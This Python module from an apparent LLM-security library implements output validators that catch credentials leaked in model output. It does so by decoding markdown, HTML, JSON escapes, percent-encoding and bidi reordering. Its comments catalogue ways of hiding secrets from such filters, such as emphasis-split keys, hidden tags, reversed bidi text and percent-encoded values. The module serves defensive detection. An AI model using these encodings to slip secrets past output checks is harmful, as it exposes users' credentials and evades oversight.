"""Output validators: treat model output as untrusted input to whatever consumes it.

(OWASP LLM05 *Improper Output Handling*, plus the data-exfiltration channel
that markdown rendering opens up for LLM01/LLM02.)
"""

from __future__ import annotations

import binascii
import bisect
import dataclasses
import hashlib
import html
import json
import math
import re
import threading
import unicodedata
from collections.abc import Callable, Iterable, Iterator, Sequence
from dataclasses import dataclass, field
from enum import StrEnum
from typing import Any, Protocol
from urllib.parse import unquote, unquote_to_bytes, urlsplit

import jsonschema

from agentsec import profiles
from agentsec.middleware.audit import REPR_ESCAPE as _REPR_ESCAPE
from agentsec.middleware.audit import unescape as _repr_unescape
from agentsec.middleware.cancel import checkpoint
from agentsec.middleware.dlp import DEFAULT_DLP, DlpPolicy
from agentsec.middleware.redact import folded as _folded
from agentsec.middleware.redact import redact_text


class Action(StrEnum):
    BLOCK = "block"  # withhold the whole output
    REDACT = "redact"  # remove the offending span, deliver the rest
    WARN = "warn"  # report only


@dataclass(frozen=True)
class Violation:
    validator: str
    message: str
    action: Action
    # Structured, value-free description (DLP matches: kind, offset, fingerprint, ...).
    detail: dict[str, Any] | None = field(default=None, compare=False)


class OutputValidator(Protocol):
    name: str

    def check(self, text: str) -> list[Violation]: ...

    def sanitize(self, text: str) -> str: ...


@dataclass
class GuardResult:
    text: str
    allowed: bool
    violations: list[Violation] = field(default_factory=list)

    @property
    def redacted(self) -> bool:
        return any(v.action == Action.REDACT for v in self.violations)


# A numeric character reference: hex digits or decimal ones, leading zeros apart.
_NUM_REF = re.compile(r"&#(?:([xX])0*([0-9a-fA-F]+)|0*([0-9]+))")


def _num_ref(m: re.Match[str]) -> str:
    x, digits = m[1] or "", m[2] or m[3]
    if len(digits) > (6 if x else 7):  # past U+10FFFF, so U+FFFD; the same kind of digits
        digits = "FFFFFFF" if x else "99999999"  # so the reference ends where it did
    return f"&#{x}{digits}"


# A character reference as HTML reads one: numeric, hex or named, the ";" optional (HTML
# accepts some named ones without it). Searching for it, not for any "&", keeps decoded
# passes off coding text full of "&&", "&mut" and query strings.
ENTITY_REF = re.compile(r"&(?:#[0-9]+|#[xX][0-9a-fA-F]+|[A-Za-z][A-Za-z0-9]{1,31});?")


def _unescape(text: str) -> str:
    """html.unescape() without its ValueError on a reference of over 4300 digits (zeros
    included), which model output can hold: same result otherwise."""
    return html.unescape(_NUM_REF.sub(_num_ref, text) if "&#" in text else text)


unescape = _unescape


_MD_INLINE = re.compile(r"\\|`+|<")
# Raw HTML a client shows as nothing, opener and closer: comment ("<!-->" included),
# processing instruction, CDATA, declaration (an ASCII letter after "<!").
_MD_HIDDEN = (("<!--", "-->", 2), ("<?", "?>", 2), ("<![CDATA[", "]]>", 9), ("<!", ">", 2))
# A tag as CommonMark reads one (a quoted attribute value may hold ">"; a stray character
# makes it text, shown) and an autolink (shown as its text).
_MD_TAG = re.compile(
    r"""<[A-Za-z][A-Za-z0-9-]*+(?:\s++[A-Za-z_:][A-Za-z0-9_.:-]*+"""
    r"""(?:\s*+=\s*+(?:[^\s"'=<>`]++|'[^']*+'|"[^"]*+"))?+)*+\s*+/?>"""
    r"|</[A-Za-z][A-Za-z0-9-]*+\s*+>"
)
_MD_AUTOLINK = re.compile(r"<([A-Za-z][A-Za-z0-9+.-]{1,31}:[^\s<>]*+|[^\s<>@]++@[^\s<>@]++)>")
# A tag as a browser reads one in an HTML block, where CommonMark's stricter rule does not
# apply ('<span hidden=x"y>', "<span/hidden>"): its name, attributes split at whitespace or
# "/", a quote opening a value only after "=". It never holds "<", so each try stops at the
# next one (linear).
_LAX_TAG = re.compile(
    r"""</?[A-Za-z][^\t\n\f\r /<>]*+(?:[^<>=]++|=[\t\n\f\r ]*+(?:"[^"<]*+"|'[^'<]*+')?+)*+>"""
)
_TAG_NAME = re.compile(r"</?([^\t\n\f\r />]+)")
TAG_NAME = _TAG_NAME
_TAG_ATTR = re.compile(r"""[\s/]([^\s/>="']+)(?:\s*=\s*([^\s"'=<>`]+|'[^']*'|"[^"]*"))?""")
# Elements whose content a browser never shows inline (or only on a click: details, dialog).
# svg too: only its <text> shows, as a drawing, so reading all of it as hidden fails closed.
_HIDDEN_TAGS = frozenset(
    "template style title script noscript select textarea details dialog datalist rp rt rtc head "
    "iframe object video audio canvas desc defs symbol metadata noembed noframes svg progress meter "
    "fencedframe".split()
)
_VOID_TAGS = frozenset(
    "area base br col embed hr img input link meta param source track wbr keygen".split()
)
VOID_TAGS = _VOID_TAGS
# A declaration that can hide an element's text (on the style with whitespace and comments
# removed, lowercased): a size or opacity under 1, display/visibility, or moving it away.
_HIDING_STYLE = re.compile(
    r"(?:^|;)(?:display:none|visibility:(?:hidden|collapse)|content-visibility:hidden"
    r"|(?:font-size|opacity|zoom|scale|(?:max-)?(?:width|height)):\+?(?:0*\.|0+(?![\d.]))"
    r"|color:transparent|position:(?:absolute|fixed)|clip|transform|text-indent:-"
    r"|(?:left|right|top|bottom|inset|margin[a-z-]*):-)"
)


def _hides(tag: str, name: str, mode: int) -> bool:
    """Whether an element opened by ``tag`` may hide its content: by its name, a ``hidden``
    or ``popover`` attribute or a hiding style (mode 1); or any attribute at all (mode 2: a
    class can hide it under the page's CSS, as can a style no list names)."""
    if name in _HIDDEN_TAGS:
        return True
    for m in _TAG_ATTR.finditer(tag, len(name) + 1):
        attr = m[1].lower()
        if mode == 2 or attr in ("hidden", "popover"):
            return True
        if attr == "style" and m[2]:
            value = m[2][1:-1] if m[2][0] in "'\"" else m[2]
            style = re.sub(r"\s+", "", re.sub(_CSS_COMMENT, "", css_decoded(value))).lower()
            if _HIDING_STYLE.search(style):
                return True
    return False


hides = _hides


def _img_alt(tag: str) -> str:
    """The alt text of an ``<img>`` start tag, else ""."""
    name = _TAG_NAME.match(tag)[1]  # type: ignore[index]
    if tag[1] == "/" or name.lower() != "img":
        return ""
    for m in _TAG_ATTR.finditer(tag, len(name) + 1):
        if m[1].lower() == "alt" and m[2]:
            return m[2][1:-1] if m[2][0] in "'\"" else m[2]
    return ""


def _rendered(text: str, breaks: re.Pattern[str], hide: int = 0) -> str:
    """``text`` as a CommonMark client lays it out inline, escapes and character references
    left for _MD_UNESCAPE: HTML comments, processing instructions, CDATA, declarations and
    tags removed, code spans and autolinks replaced by their text. None spans a match of
    ``breaks`` (where the paragraph ends), and a backslash escape starts none, as in
    CommonMark. ``hide`` (see _hides): the content of an element that may hide it is dropped
    too, until its own end tag closes it. The end tag of an element around it does not: a
    browser reads it as raw text ("<b><style></b>-</style>"), ignores it, or re-opens the
    hidden element after it (adoption agency: "<b><div hidden>x</b>-</div>"), so it is ignored
    (fail closed). Linear: each closer is searched again only past the last one found, each
    backtick run is found by bisect, each open element is popped once."""
    blanks = [m.start() for m in breaks.finditer(text)]
    runs: dict[int, list[int]] = {}
    for run in re.finditer("`+", text):
        runs.setdefault(len(run[0]), []).append(run.start())
    seen: dict[str, int] = {}  # closer -> first index found at or after its last search
    # A link's destination and title ("[](</div>)", "[](x</div>)") hold no tag a browser sees.
    dests = [m.span(2) for m in _MD_LINK.finditer(text) if m[2]] if hide else []
    dest_starts = [s for s, _ in dests]

    def one_paragraph(i: int, j: int) -> bool:
        b = bisect.bisect_left(blanks, i)
        return b == len(blanks) or blanks[b] >= j

    def in_dest(i: int) -> bool:
        b = bisect.bisect_right(dest_starts, i) - 1
        return b >= 0 and i < dests[b][1]

    out: list[str] = []
    stack: list[str] = []  # open elements' names
    opened: dict[str, list[int]] = {}  # each name's open elements, by stack index
    hidden = -1  # stack index of the outermost open element that hides its content
    pos = i = 0
    while m := _MD_INLINE.search(text, i):
        i, end, keep, tag = m.start(), -1, "", None
        if text[i] == "\\":
            i += 2  # an escaped "`" or "<" is text
            continue
        if text[i] == "`":
            k = len(m[0])
            starts = runs.get(k, [])
            b = bisect.bisect_right(starts, i)
            if b < len(starts) and one_paragraph(i, starts[b]):
                code = re.sub(r"\r\n|\r|\n", " ", text[i + k : starts[b]])
                keep = code[1:-1] if code[:1] == code[-1:] == " " and code.strip(" ") else code
                end = starts[b] + k
            else:
                i += k
                continue
        else:
            for opener, closer, skip in _MD_HIDDEN:
                if not text.startswith(opener, i) or (
                    opener == "<!" and not ("A" <= text[i + 2 : i + 3].upper() <= "Z")
                ):
                    continue
                j = seen.get(closer, -2)
                if j != -1 and j < i + skip:
                    j = seen[closer] = text.find(closer, i + skip)
                if j != -1 and one_paragraph(i, j):
                    end = j + len(closer)
                break
            if end == -1 and (
                t := _MD_TAG.match(text, i)
                or _MD_AUTOLINK.match(text, i)
                or (_LAX_TAG.match(text, i) if hide else None)
            ):
                if one_paragraph(i, t.end()):
                    end = t.end()
                    # a broken image shows its alt text; read with it (hide 0) and without
                    keep = t[1] if t.re is _MD_AUTOLINK else "" if hide else _img_alt(t[0])
                    if hide and t.re is not _MD_AUTOLINK and not in_dest(i):
                        tag = t[0]
            if end == -1:
                i += 1
                continue
        if hidden == -1:
            out += (text[pos:i], keep)
        if tag is not None:
            name = _TAG_NAME.match(tag)[1].lower()  # type: ignore[index]
            if tag[1] == "/":
                at = opened.get(name, [])
                # pop to the nearest open one of that name, unless it is around the hidden one
                while at and at[-1] >= hidden:
                    opened[top := stack.pop()].pop()
                    if top == name:
                        break
                if len(stack) <= hidden:
                    hidden = -1
            elif name not in _VOID_TAGS:  # "<span/>" opens one, as in HTML
                opened.setdefault(name, []).append(len(stack))
                stack.append(name)
                if hidden == -1 and _hides(tag, name, hide):
                    hidden = len(stack) - 1
        pos = i = end
    return "".join(out) + ("" if hidden != -1 else text[pos:])


_TABLE_PARTS = frozenset("table td th caption tr tbody thead tfoot colgroup col".split())
# Between a table and the text around it, and between cells: a line break, and a NUL that
# protected-string matching (which skips whitespace) does not read through.
_TABLE_BREAK = "\n\x00\n"


def _fostered(text: str) -> str:
    """``text`` as HTML foster parenting lays a table out: text sitting directly in a table
    (outside td, th and caption) moves to just before it in its enclosing context (the root,
    or the cell around a nested table), so it reads right after the text there. Each cell's
    text follows on its own line, and a table ends in a break (_TABLE_BREAK), so text after it
    does not join text before it. A table's fostered text is also read joined to its first
    cell's text, on a line of its own ("<table><td>6789</td>123-45-</table>"). Table tags are
    removed, so a second call changes nothing. Linear: one pass over the tags, each piece of
    text appended at most twice."""
    root: list[str] = []
    cells: list[str] = []  # each closed cell's text, read on its own line
    joined: list[str] = []  # each table's fostered text then its first cell's text
    # (True, the cell's text, [], []) for an open cell; (False, where its fostered text goes,
    # its fostered text, its first cell's text once closed) for an open table. Cells sit in
    # tables, tables in cells or the root.
    stack: list[tuple[bool, list[str], list[str], list[str]]] = []
    pos = 0

    def keep(seg: str) -> None:
        if not stack:
            root.append(seg)
        elif stack[-1][0] or seg.strip():  # whitespace directly in a table shows nothing
            stack[-1][1].append(seg)
            if not stack[-1][0]:
                stack[-1][2].append(seg)

    def close_cell() -> None:
        cells.append(cell := "".join(stack.pop()[1]))
        if stack and not stack[-1][3]:
            stack[-1][3].append(cell)

    def close_table() -> list[str]:
        _, out, fostered, first = stack.pop()
        if fostered and first:
            joined.append("".join(fostered) + first[0])
        return out

    for m in _LAX_TAG.finditer(text):
        name = _TAG_NAME.match(m[0])[1].lower()  # type: ignore[index]
        if name not in _TABLE_PARTS:
            continue
        keep(text[pos : m.start()])
        pos, end = m.end(), m[0][1] == "/"
        if name == "table":
            if end or (stack and not stack[-1][0]):  # "<table>" in a table closes it
                while stack and stack[-1][0]:
                    close_cell()
                if stack:
                    close_table().append(_TABLE_BREAK)
            if not end:
                stack.append((False, stack[-1][1] if stack else root, [], []))
            continue
        if stack and stack[-1][0]:  # a row, section or new cell ends the cell
            close_cell()
        if stack and not end and name in ("td", "th", "caption"):
            stack.append((True, [], [], []))
    keep(text[pos:])
    while stack:
        if stack[-1][0]:
            close_cell()
        else:
            close_table()
    return _TABLE_BREAK.join(["".join(root), *cells, *joined])


def _drop_underscores(text: str) -> str:
    """Underscore runs that may be emphasis: all but those between two letters or digits
    (intraword, as in "ghp_", "_" never emphasises)."""
    return re.sub(
        "_+",
        lambda m: (
            m[0]
            if text[m.start() - 1 : m.start()].isalnum() and text[m.end() : m.end() + 1].isalnum()
            else ""
        ),
        text,
    )


_STRING_LEVELS = 8  # as gateway outbound: JSON in JSON doubles each backslash, so a run of 256
_MIDDLE_READ_BUDGET = 20_000  # characters of middle decode levels also read rendered


def _string_unescape(m: re.Match[str]) -> str:
    # A whitespace escape reads as a space, not a line break: the JSON around a value stays in
    # this reading, and at a line start "key = value"} would read as an assignment.
    return " " if m[0] in ("\\n", "\\r", "\\t", "\\b", "\\f") else _repr_unescape(m)


def _string_levels(text: str) -> list[str]:
    """``text`` with its string escapes decoded once, twice, ... (each level that differs).
    Every level is kept: a client that decodes JSON in JSON sees a middle one exactly, and a
    further decode can break the value there ("123-45-6789\\x41" -> "...6789A")."""
    levels: list[str] = []
    while "\\" in text and len(levels) < _STRING_LEVELS:
        decoded = _REPR_ESCAPE.sub(_string_unescape, text)
        if decoded == text:
            break
        levels.append(text := decoded)
    return levels


string_levels = _string_levels


_PERCENT_ROUNDS = 3  # "%25255A" -> "%255A" -> "%5A" -> "Z"
# Characters of a line read around each %XX run or form "+" run. shortcut: a protected string
# longer than this with only one end encoded is not read whole; raise it if one shows up.
_PCT_CONTEXT = 4096
_PCT_RUN = re.compile(r"(?:%[0-9A-Fa-f]{2}|%[uU][0-9A-Fa-f]{4})+")
_PCT_U = re.compile(r"%[uU]([0-9A-Fa-f]{4})")  # IIS "%u005A"
_PCT_OVERLONG = re.compile(r"%[Cc]([01])%([89AaBb][0-9A-Fa-f])")  # "%C1%9A" = "Z" to a lax decoder
# "+" read as a space in a query or form value: after "=" or "?", or (runs of) "+" joining 3+
# words, "-" and other value characters included ("ZEBRA-+++CANARY"), or one "+" with two
# value characters on one side ("are+HelperBot", "Bot,+the": a client encodes the raw spaces
# and keeps the "+"). Code's "a+b" and "i+1" have one on each side. No branch can scan past
# the next "=", "?", space or "&", so a search stays linear.
_FORM_RUN = re.compile(
    r"[=?][^\s&=?+]*\+|[^\s&=?+]\++[^\s&=?+]+\++[^\s&=?+]"
    r"|[^\s&=?+]{2}\+[^\s&=?+]|[^\s&=?+]\+[^\s&=?+]{2}"
)


def _pct_char(m: re.Match[str]) -> str:
    n = int(m[1], 16)
    return m[0] if 0xD800 <= n < 0xE000 else chr(n)


def _pct_decode(text: str) -> str:
    """One round of %XX decoding, as lenient servers do: IIS %uXXXX and overlong 2-byte UTF-8
    too."""
    if "%u" in text or "%U" in text:
        text = _PCT_U.sub(_pct_char, text)
    text = _PCT_OVERLONG.sub(lambda m: chr(int(m[1]) << 6 | int(m[2], 16) & 0x3F), text)
    return unquote(text)


def _pct_hit(line: str, m: re.Match[str]) -> bool:
    """Whether the %XX run ``m`` decodes to something a reader sees: not only invalid UTF-8
    (SQL's "LIKE '%ab%'"), and whitespace only between two visible characters ("ZEB%20RA",
    "Bot,%20the", "Project:%09Falcon"; not "a %20 b", nor a lone path segment "/docs/%20/")."""
    decoded = _pct_decode(m[0]).replace("�", "")
    if not decoded.isspace():
        return decoded != ""
    s, e = m.span()
    if s == 0 or e == len(line):
        return False
    a, b = line[s - 1], line[e]
    return not (a.isspace() or b.isspace() or a == b == "/")


def _pct_windows(line: str) -> Iterator[str]:
    """The parts of ``line`` within _PCT_CONTEXT of a %XX run that decodes to something
    (_pct_hit) or of a form "+" run, overlapping parts merged."""
    spans = [m.span() for m in _PCT_RUN.finditer(line) if _pct_hit(line, m)]
    if "+" in line:
        spans += [m.span() for m in _FORM_RUN.finditer(line)]
    lo = hi = -1
    for s, e in sorted(spans):
        if hi < 0 or s - _PCT_CONTEXT > hi:
            if hi >= 0:
                yield line[lo:hi]
            lo = max(0, s - _PCT_CONTEXT)
        hi = max(hi, min(len(line), e + _PCT_CONTEXT))
    if hi >= 0:
        yield line[lo:hi]


def _pct_rounds(text: str) -> list[str]:
    """``text`` %XX-decoded once, twice, ... (each round that differs, at most
    _PERCENT_ROUNDS). Every round is read: a server that decodes once sees round 1, and a
    later round can break the value there ("...alpha%25CC%2581" adds U+0301 to the "a")."""
    rounds: list[str] = []
    for _ in range(_PERCENT_ROUNDS):
        if "%" not in text or (decoded := _pct_decode(text)) == text:
            break
        rounds.append(text := decoded)
    return rounds


pct_rounds = _pct_rounds


def _percent_view(*sources: str) -> str:
    """Every line of ``sources`` that holds %XX or "+" (each distinct line once), cut to the
    windows around what may decode (_pct_windows), read as a URL or form handler reads it:
    each %XX round (_pct_rounds) and, where a form "+" run is, "+" read as a space then
    decoded; the last round of each also HTML-decoded ("%26%2390;" -> "&#90;" -> "Z"). Each
    distinct reading once, one per line. Not cached: a cache saved no measurable time, and
    would keep recent argument text in memory."""
    lines = dict.fromkeys(
        line for src in sources if "%" in src or "+" in src for line in src.split("\n")
    )
    out: dict[str, None] = {}
    for line in lines:
        checkpoint()
        if "%" not in line and "+" not in line:
            continue
        for seg in _pct_windows(line):
            chains = [_pct_rounds(seg)]
            if "+" in seg and _FORM_RUN.search(seg):
                form = seg.replace("+", " ")
                chains.append(_pct_rounds(form) or [form])
            for rounds in chains:
                out.update(dict.fromkeys(rounds))
                if rounds and "&" in rounds[-1]:
                    out[_unescape(rounds[-1])] = None
    return "\n".join(out)


def _percent_views(text: str) -> list[str]:
    """``text`` as a URL or form handler reads it (see _percent_view); [] if nothing decodes."""
    view = _percent_view(text)
    return [view] if view else []


# Explicit bidi controls (UAX #9 X1-X10): opener -> (isolate, right-to-left, override).
_BIDI_OPEN = {
    "\u202a": (False, False, False),  # LRE
    "\u202b": (False, True, False),  # RLE
    "\u202d": (False, False, True),  # LRO
    "\u202e": (False, True, True),  # RLO
    "\u2066": (True, False, False),  # LRI
    "\u2067": (True, True, False),  # RLI
    "\u2068": (True, False, False),  # FSI: its direction is found per P2/P3
}
_BIDI_EXPLICIT = re.compile("[\u202a-\u202e\u2066-\u2069]")  # an opener, PDF or PDI
_BIDI_PARAGRAPH = re.compile("([\n\r\u2029\x1c-\x1e\x85])")
_BIDI_DEPTH = 125  # UAX #9 max_depth: a client applies an override nested this deep
_BIDI_CONTROL = re.compile("[\u061c\u200f\u202a-\u202e\u2066-\u2069]")
_BIDI_NEUTRAL = frozenset(("B", "S", "WS", "ON", "BN", "LRI", "RLI", "FSI", "PDI"))


def _bidi_rtl(text: str) -> bool:
    """Whether a bidi client could show ``text`` in an order other than as stored."""
    return (
        bool(_BIDI_CONTROL.search(text))
        or not text.isascii()
        and any(unicodedata.bidirectional(c) in ("R", "AL", "AN") for c in text)
    )


def _bidi_strong_rtl(text: str) -> bool:
    return not text.isascii() and any(unicodedata.bidirectional(c) in ("R", "AL") for c in text)


def _bidi_resolve(types: list[str], level: int, sos: str, eos: str) -> list[int]:
    """W1-W7, N1-N2 and I1-I2 over one run at explicit ``level``: each character's level.
    ``sos``/``eos``: the direction at its edges (X10), from the higher of its level and the
    level beside it, so a neutral between two embeddings takes theirs."""
    edge = "R" if level % 2 else "L"
    if len(set(types)) == 1 and types[0] in ("L", "R"):  # an override's run: one direction
        return [level + (types[0] == ("L" if level % 2 else "R"))] * len(types)
    strong = sos
    for i, t in enumerate(types):  # W1-W3, W7 left to right
        if not i & 4095:
            checkpoint()  # a gateway check past its CPU budget stops here
        if t == "NSM":
            t = types[i - 1] if i else sos
        if t in ("EN", "EN*") and strong == "AL":
            t = "AN"
        elif t in ("EN", "EN*") and strong == "L":
            t = "EN*"  # W7: shown as L, kept apart until the number rules are done
        if t in ("L", "R", "AL"):
            strong = t
        types[i] = "R" if t == "AL" else t
    n = len(types)
    num = lambda t: "EN" if t == "EN*" else t  # noqa: E731
    # W4 in order (a changed separator is the next one's neighbour); only separators change.
    for i in [k for k in range(1, n - 1) if types[k] in ("ES", "CS")]:
        a, b = num(types[i - 1]), num(types[i + 1])
        if types[i] in ("ES", "CS") and a == b == "EN" or types[i] == "CS" and a == b == "AN":
            types[i] = types[i - 1]
    for order in (range(n), range(n - 1, -1, -1)):  # W5
        near = None
        for i in order:
            if types[i] == "ET" and near:
                types[i] = near
            t = types[i]
            near = t if t in ("EN", "EN*") else near if t == "ET" else None
    types = ["L" if t == "EN*" else "ON" if t in ("ES", "ET", "CS") else t for t in types]  # W6
    out: list[int] = []
    i = 0
    while i < n:
        t = types[i]
        if t in _BIDI_NEUTRAL:  # N1, N2: a neutral run takes the direction around it
            j = i
            while j < n and types[j] in _BIDI_NEUTRAL:
                j += 1
            before = ("R" if types[i - 1] in ("R", "EN", "AN") else "L") if i else sos
            after = ("R" if types[j] in ("R", "EN", "AN") else "L") if j < n else eos
            t = before if before == after else edge
            out += [level + (t == ("L" if level % 2 else "R"))] * (j - i)
            i = j
            continue
        if level % 2:  # I2
            out.append(level + (t in ("L", "EN", "AN")))
        else:  # I1
            out.append(level + (t == "R") + 2 * (t in ("EN", "AN")))
        i += 1
    return out


def _fsi_directions(line: str) -> dict[int, bool]:
    """Each FSI's direction (P2/P3): right-to-left when the first strong character before
    its PDI, nested isolates skipped, is R or AL (an RLM or ALM too). One pass."""
    found: dict[int, bool] = {}
    open_isolates: list[int] = []
    for at, ch in enumerate(line):
        if ch in "\u2066\u2067\u2068":
            open_isolates.append(at)
        elif ch == "\u2069":
            if open_isolates:
                open_isolates.pop()
        elif open_isolates and line[top := open_isolates[-1]] == "\u2068" and top not in found:
            if (kind := unicodedata.bidirectional(ch)) in ("L", "R", "AL"):
                found[top] = kind != "L"
    return found


def _bidi_line(line: str, base: int = 0) -> str:
    """One paragraph in the order a bidi client shows it at paragraph level ``base``: the
    explicit controls, then the weak, neutral and implicit rules in each level's run (an
    isolate is read as an embedding), then L2. The controls themselves show as nothing."""
    chars: list[str] = []
    types: list[str] = []
    explicit: list[int] = []
    # (level, override direction or None, isolate)
    stack: list[tuple[int, bool | None, bool]] = [(base, None, False)]
    over = 0  # openers past max_depth: their closers close nothing real
    fsi_rtl = _fsi_directions(line) if "\u2068" in line else {}
    if not _BIDI_EXPLICIT.search(line):
        # No explicit control: every character at the paragraph level, read in one C pass.
        chars, types = list(line), list(map(unicodedata.bidirectional, line))
        explicit, line = [base] * len(chars), ""
    for at, ch in enumerate(line):
        if not at & 4095:
            checkpoint()
        if (opened := _BIDI_OPEN.get(ch)) is not None:
            isolate, rtl, override = opened
            rtl = fsi_rtl.get(at, rtl)
            level = stack[-1][0]
            level = level + 1 + ((level % 2 == 1) == rtl)  # the next odd (rtl) or even level
            if level <= _BIDI_DEPTH and not over:
                stack.append((level, rtl if override else None, isolate))
            else:
                over += 1
        elif ch in ("\u202c", "\u2069"):  # PDF closes an embedding or override, PDI an isolate
            if over:
                over -= 1
            elif ch == "\u202c":
                if len(stack) > 1 and not stack[-1][2]:
                    stack.pop()
            elif any(s[2] for s in stack[1:]):
                while not stack.pop()[2]:
                    pass
        else:
            level, forced, _ = stack[-1]
            chars.append(ch)
            types.append(
                unicodedata.bidirectional(ch) if forced is None else "R" if forced else "L"
            )
            explicit.append(level)
    levels: list[int] = []
    i = 0
    while i < len(explicit):
        j = i
        while j < len(explicit) and explicit[j] == explicit[i]:
            j += 1
        side = (explicit[i - 1] if i else base, explicit[j] if j < len(explicit) else base)
        sos, eos = ("R" if max(explicit[i], lv) % 2 else "L" for lv in side)
        levels += _bidi_resolve(types[i:j], explicit[i], sos, eos)
        i = j
    # L2 reverses the runs at each level from the highest down to 1. Levels with none between
    # them reverse the same runs, so a gap of two reverses a run twice (no change): only each
    # gap's parity counts, and the levels compress to that.
    rank: dict[int, int] = {}
    last = prev = 0
    for lv in sorted(set(levels)):
        rank[lv] = last = last + (lv - prev) % 2 if rank else lv % 2
        prev = lv
    shown = "".join(chars)
    marks = "".join(chr(0x100 + rank[lv]) for lv in levels)  # a level as a character
    for k in range(max(rank.values(), default=0), 0, -1):
        spans = [m.span() for m in re.finditer(f"[{chr(0x100 + k)}-\U0010ffff]+", marks)]
        out: list[str] = []
        out_marks: list[str] = []
        at = 0
        for i, j in spans:
            out += (shown[at:i], shown[i:j][::-1])
            out_marks += (marks[at:i], marks[i:j][::-1])
            at = j
        shown, marks = "".join(out) + shown[at:], "".join(out_marks) + marks[at:]
    return shown


def _bidi_shown(text: str) -> list[str]:
    """``text`` as a bidi client shows it at left-to-right paragraph level and, when it holds a
    right-to-left letter or mark, at right-to-left level too (a client may take the level from
    the first strong letter, or be set right-to-left)."""
    parts = _BIDI_PARAGRAPH.split(text)
    rtl = [not i % 2 and _bidi_rtl(p) for i, p in enumerate(parts)]
    shown = ["".join(_bidi_line(p) if r else p for p, r in zip(parts, rtl, strict=True))]
    # A backstop for what the reading above models wrong: a client shows the pieces between
    # controls in some order, and a split value is most often pieces swapped end to end.
    if any(_BIDI_CONTROL.search(p) for p, r in zip(parts, rtl, strict=True) if r):
        shown.append(
            "".join(
                "".join(_BIDI_CONTROL.split(p)[::-1]) if r else p
                for p, r in zip(parts, rtl, strict=True)
            )
        )
    held = [r and _bidi_strong_rtl(p) for p, r in zip(parts, rtl, strict=True)]
    if any(held):
        shown.append(
            "".join(_bidi_line(p, 1) if h else p for p, h in zip(parts, held, strict=True))
        )
    return shown


def _readings(text: str) -> list[str]:
    """The decoded and rendered readings of ``text`` (see _also_decoded)."""
    decoded: list[str] = []
    if "<" in text and (fostered := _fostered(text)) != text:
        decoded += [fostered, *_readings(fostered)]  # "123-45-<table><td>x</td>6789</table>"
    if "&" in text:
        decoded.append(_unescape(text))
    if "\\" in text:
        decoded.append(_MD_ESCAPE.sub(r"\1", text))
        if "&" in text:
            decoded.append(_MD_UNESCAPE.sub(lambda m: m[1] or _unescape(m[0]), text))
    if any(c in text for c in "<`*~_["):
        for breaks in (_BLANK_LINE, _SPAN_BREAK):
            # Hidden HTML ("<span hidden>", display:none, <template>) inside a value is not
            # shown, so it splits nothing: read with what may hide dropped, two ways.
            for hide in (0, 1, 2) if "<" in text else (0,):
                checkpoint()
                shown = _MD_UNESCAPE.sub(
                    lambda m: m[1] or _unescape(m[0]), _rendered(text, breaks, hide)
                )
                bare = re.sub(r"[*~]+", "", _link_texts(shown))
                decoded += (shown, bare, _drop_underscores(bare))
                if "![" in shown:  # a loaded image ("![-](data:...)", a pixel) shows no alt
                    decoded.append(re.sub(r"[*~]+", "", _link_texts(shown, alt=False)))
    # A bidi client reorders what it shows: "\u202e<key reversed>\u202c" shows the key, and so
    # does "\u202b<second half>\u200f<first half>\u202c". Read every reading so (markup,
    # entities, escapes removed) as a bidi client shows it.
    return decoded + [
        shown for r in dict.fromkeys((text, *decoded)) if _bidi_rtl(r) for shown in _bidi_shown(r)
    ]


# --------------------------------------------------------------------------- validators
def _also_decoded(text: str, check: Callable[[str], list[Violation]]) -> list[Violation]:
    """``check`` on ``text`` and on it decoded as a markdown or HTML client shows it:
    "&#8203;" inside a key renders as a zero-width space and "ghp\\_" as "ghp_", so the
    reader sees the whole key. HTML-decoded, backslash escapes removed, and both decoded in
    one pass as CommonMark does. Then as rendered: markup that shows as nothing or only
    restyles ("<!---->", "<wbr>", "<b></b>", a code span, "**", "~~", "_", a link) splits no
    value ("ghp_ab**cd**ef" shows the whole key). Rendered three ways, so a value holding a
    literal "*" or "_" still matches one: HTML and code spans read; then links, "*" and "~"
    runs dropped too; then underscores that may be emphasis. Each with paragraphs ending only
    at blank lines, and again at any line that may end one (a list item, heading or HTML
    line breaks a comment or tag that spans it, so its text shows). sanitize() only removes what it
    finds raw, so a value found only decoded fails the guard's recheck and the output is
    withheld (fail closed).

    Each reading is also made of the text with its JSON (and repr) string escapes decoded,
    level by level up to _STRING_LEVELS (JSON in JSON): a JSON-mode answer's client and a tool
    reading a JSON body decode "\\u0067hp_" to "ghp_". Every level is checked as is; each
    is read rendered too, but past _MIDDLE_READ_BUDGET characters middle levels only as is,
    so an escape chain that sheds a few characters a level does not cost 8 full readings.

    Text holding "%" is read URL-decoded too (see _percent_views): a tool's server decodes
    "%5AEBRA" in a query string to "ZEBRA"."""
    found = check(text)
    for variant in _variants(text):
        checkpoint()  # a timed-out check stops here, not after every reading
        found += [v for v in check(variant) if v not in found]
    return found


# Per OutputGuard.process call and thread: text -> its variants, so the guard's validators
# decode it once, not once each. Cleared when the call ends: no argument text outlives it.
_VARIANT_MEMO = threading.local()
_VIEW_CHUNK = 32_000  # chars of the %XX view per scan


def _variants(text: str) -> list[str]:
    """The readings of ``text`` that _also_decoded checks besides ``text`` itself."""
    memo: dict[str, list[str]] | None = getattr(_VARIANT_MEMO, "memo", None)
    if memo is not None and (hit := memo.get(text)) is not None:  # keyed on the exact text
        return hit
    decoded: list[str] = []
    levels = [text, *_string_levels(text)]
    budget = max(_MIDDLE_READ_BUDGET, len(levels[1]) // 2 if len(levels) > 1 else 0)
    for i, level in enumerate(levels):
        checkpoint()
        decoded.append(level)
        if i < 2 or i == len(levels) - 1 or (budget := budget - len(level)) >= 0:
            decoded += _readings(level)
    # Percent- and plus-decoded views of the text and its deepest string level, each also
    # HTML-decoded ("%26%2390;" -> "&#90;" -> "Z"). Not read rendered: a server that decodes
    # %XX renders no markdown.
    if view := _percent_view(*dict.fromkeys((text, levels[-1]))):
        # Its lines are separate readings: checked in line-aligned chunks, so no scan passes
        # the DLP scan limit (a scan_limit block on a large answer with many links) and a
        # timed-out check stops after one short scan (checkpoint() between variants).
        chunk: list[str] = []
        size = 0
        for line in view.split("\n"):
            if chunk and size + len(line) > _VIEW_CHUNK:
                decoded.append("\n".join(chunk))
                chunk, size = [], 0
            chunk.append(line)
            size += len(line) + 1
        decoded.append("\n".join(chunk))
    out = [v for v in dict.fromkeys(decoded) if v != text]
    if memo is not None:
        memo[text] = out
    return out


variants = _variants


class SecretLeakValidator:
    """Credentials and keys in output. Redacts by default."""

    name = "secret_leak"

    def __init__(self, action: Action = Action.REDACT) -> None:
        self.action = action

